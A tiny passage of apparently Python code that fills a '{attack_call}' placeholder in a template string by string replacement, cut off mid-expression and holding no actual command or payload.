        .replace("{attack_call}", attack_call)
    )
